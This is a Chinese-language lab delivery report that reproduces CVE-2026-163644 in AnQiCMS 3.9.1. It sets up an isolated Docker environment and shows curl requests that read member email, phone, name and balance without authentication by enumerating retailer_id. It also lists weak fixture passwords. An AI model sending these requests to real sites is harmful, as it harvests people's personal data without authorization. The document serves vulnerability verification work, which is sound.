# AnQiCMS 3.9.1 漏洞复现交付

## 概述

- 软件/版本：AnQiCMS 3.9.1（上游 GitHub tag `v3.9.1`，公告影响范围 `< 3.9.2`；修复 commit
  `0ad495434affebd6fbd1fab33189efcd5c058742`）
- 镜像：`anqicms:3.9.1`（role=`repro`），digest
  `sha256:1b1e5bf4459bd85f309b693c18a98344149e17b1bf017fa071953c1c57db7ae2`
- 单容器实验环境：Alpine 3.23 + PostgreSQL 16 + AnQiCMS Go 服务（API 端口 `8001/tcp`）
- 外部镜像 tar（**不在交付目录内**）：`<外部 tar 目录>/anqicms_3.9.1_w030.tar`，
  209007104 字节，sha256 `ce2a2a5da9f9cf40fdc797cc8b53af0ea2c3ed7129e0238739753d05f25f5410`
  （与 `MANIFEST.json` 的 `image.tar_sha256`/`image.tar_bytes` 一致）
- 交付 CVE：
  - `CVE-2026-163644`（种子，PASS）—— `/api/retailer/info` 缺少 `UserAuth` 中间件，
    未认证按 `retailer_id` 遍历读取会员记录（邮箱、手机号、真实姓名、余额、邀请码，CWE-639）
- 每条 CVE 的详细报告：`REPORT-CVE-2026-163644.md`
- 扩展检索记录：`docs/CVE-2026-163644-nvd-candidates.md`（关键词 `anqicms`，通道 `api+cveorg`，
  命中 7 / 候选 6 / 已选 2：`CVE-2026-163643`、`CVE-2026-163642`；两者均为本轮队列中的其他 seed，
  `nightly.py claim-cve` 返回 `QUEUE_SEED_CVE` 而跳过，本轮未新增候选 CVE）

## 1. 镜像导入与启动

```bash
# 1) 导入镜像（tar 在外部 tar 目录，不在本交付目录内）
docker load -i <外部 tar 目录>/anqicms_3.9.1_w030.tar
docker images | grep 'anqicms.*3.9.1'

# 2) 启动单容器环境（-P 每次分配新的随机宿主机端口；验证前用 docker port 现查）
docker run -d --name anqicms-repro -P anqicms:3.9.1
PORT=$(docker port anqicms-repro 8001/tcp | head -1 | sed 's/.*://')
echo "api=http://127.0.0.1:$PORT"

# 3) 就绪探针（首次启动约 10~20 秒：initdb + 建库 + 首次 AutoMigrate + 夹具用户写入）
for i in $(seq 1 90); do
  curl -sS --noproxy '*' -m 3 -o /dev/null "http://127.0.0.1:$PORT/" && echo ready && break
  sleep 1
done
```

- 容器内：PostgreSQL 16（`127.0.0.1:5432`，库 `anqicms`，角色 `anqicms`，口令 `anqicms_lab_pw`）、
  AnQiCMS server（`/app/anqicms -port 8001`，监听 `0.0.0.0:8001`）。
- 只暴露 `8001/tcp`。运行时不需要特权、宿主网络、docker.sock 或额外挂载（容器以 `postgres` 用户运行）。
- 夹具数据：入口脚本 `/opt/anqicms/entrypoint.sh` 在站点首次自动迁移后执行
  `/opt/anqicms/seed-users.sql`，写入 3 条合成会员记录（id=2 `retailer_zhang`、id=3 `member_li`、
  id=4 `retailer_wang`；邮箱为 `*.lab.example`、假手机号；非真实个人数据）。
- 另有后台夹具（`/opt/anqicms/seed-admin.sql`，同时用于后续同版本 CVE 追加复现）：默认管理员
  `admin`（AnQiCMS 初始化自带，口令 `123456`）、受限权限分组 `lab-editor`（仅 `/archive`）下的
  管理员 `editor`（口令同 `123456`），并把 `safe.admin_captcha_off` 置 1（关闭后台登录图形验证码，
  入口脚本随后重启一次 AnQiCMS 让设置生效）。均为实验夹具配置，生产环境请勿照搬。

## 2. 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-163644 | PASS | 60 | evidence/CVE-2026-163644.pcap | poc/cve-2026-163644.py | REPORT-CVE-2026-163644.md | 未认证 GET /api/retailer/info?retailer_id=2..4 返回 code=0 与完整会员记录（id=2 email=zhang.wei@lab.example phone=13900000002 real_name=张伟 balance=123456 invite_code=INV-8F3K2A9C；id=3 非分销员同样泄露；共 3 条不同用户 PII）；对照：同组 /api/retailer/statistics 与 /api/user/detail 未登录返回 code=1001 需要登录，retailer_id=999999 返回 code=-1 查询失败 |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 3. 快速复现

```bash
# 对照：同组挂了 UserAuth 的接口未登录被拒
curl -sS --noproxy '*' "http://127.0.0.1:$PORT/api/retailer/statistics"
#   -> {"code":1001,"msg":"该操作需要登录，请登录后重试"}

# 触发：未认证读取任意会员记录（email / phone / real_name / balance / invite_code）
curl -sS --noproxy '*' "http://127.0.0.1:$PORT/api/retailer/info?retailer_id=2"
```

完整 PoC（含对照组、遍历 3 个 id、nonce 绑定）见 `poc/cve-2026-163644.py`；
交付证据为 `evidence/CVE-2026-163644.pcap`（sha256 见 `evidence/SHA256SUMS`）。

## 4. 边界说明

- 夹具用户为合成数据，非真实个人信息；报告只描述自建 3.9.1 单容器的实测结果。
- 修复版本 3.9.2 的行为仅做源码 diff 对照，未在交付镜像内运行。
- 本容器使用弱默认口令（数据库角色 `anqicms`、后台 `admin`/`editor` 口令 `123456`），只应用于
  隔离的实验环境；**严禁暴露到公网或不可信网络**。
- 扩展：本轮 NVD/CVE.org 检索出的 2 个候选均为队列中的其他 seed（`QUEUE_SEED_CVE`），按规则跳过，
  未在本项目复现，也未创建候选文件；详见 `docs/CVE-2026-163644-nvd-candidates.md`。
